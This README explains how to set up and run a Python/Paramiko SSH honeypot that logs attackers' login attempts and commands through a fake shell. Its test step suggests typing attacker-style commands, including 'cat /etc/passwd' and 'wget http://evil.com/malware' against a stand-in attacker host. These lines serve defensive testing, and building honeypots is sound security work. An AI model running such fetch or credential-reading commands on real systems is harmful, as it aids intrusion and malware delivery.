# 🍯 SSH Honeypot

A low-interaction SSH honeypot built with Python and Paramiko.
Logs every connection, credential attempt, and command — without giving attackers access to anything real.

---

## 📁 Files in This Folder

| File | Purpose |
|---|---|
| `honeypot.py` | ✅ Main server — **run this** |
| `paramiko_server.py` | SSH auth handler & credential logger |
| `generate_keys.sh` | Generates the RSA host key (run once) |
| `requirements.txt` | Python dependencies |
| `server.key` | Auto-generated RSA host key |
| `honeypot.log` | Live log file (auto-created on first run) |

---

## 🚀 Step-by-Step: How to Run

### Step 1 — Open Terminal
```bash
cd ~/Desktop/honeypot
```

### Step 2 — Install Dependencies *(one time only)*
```bash
pip3 install -r requirements.txt
```

### Step 3 — Generate Host Key *(one time only)*
```bash
bash generate_keys.sh
```
> Creates `server.key` — the RSA identity your fake SSH server uses.

### Step 4 — Start the Honeypot
```bash
python3 honeypot.py
```
Expected output:
```
SSH Honeypot listening on 0.0.0.0:2222
Logging to: honeypot.log
Press Ctrl+C to stop.
```

### Step 5 — Test It *(open a new terminal tab)*
```bash
ssh -p 2222 root@127.0.0.1
```
- Enter **any wrong password** → rejected (intentional, to collect more guesses)
- Enter **any password again** → you're "in" the fake shell
- Try: `ls`, `whoami`, `cat /etc/passwd`, `wget http://evil.com/malware`

### Step 6 — Watch the Live Log *(open another terminal tab)*
```bash
tail -f honeypot.log
```

---

## 🛑 How to Stop
Press `Ctrl+C` in the honeypot terminal, or:
```bash
kill $(lsof -ti :2222)
```

---

## ⚙️ Optional Flags
```bash
python3 honeypot.py --port 2222        # Change port
python3 honeypot.py --host 0.0.0.0    # Change bind IP
python3 honeypot.py --log mylog.log   # Change log filename
```

---

## 🧪 Fake Shell Commands
| Command | Response |
|---|---|
| `ls` | Fake directory listing |
| `whoami` | `root` |
| `id` | `uid=0(root) gid=0(root)` |
| `uname -a` | Fake Ubuntu kernel string |
| `cat /etc/passwd` | Fake user list |
| `pwd` | `/root` |
| `hostname` | `ubuntu` |
| `ifconfig` | Fake network interface |
| `ps aux` | Fake process list |
| anything else | `command not found` |

---

## ⚠️ Ethics
> Only run on machines and networks **you own**. For real-world use, deploy on a cloud VPS.
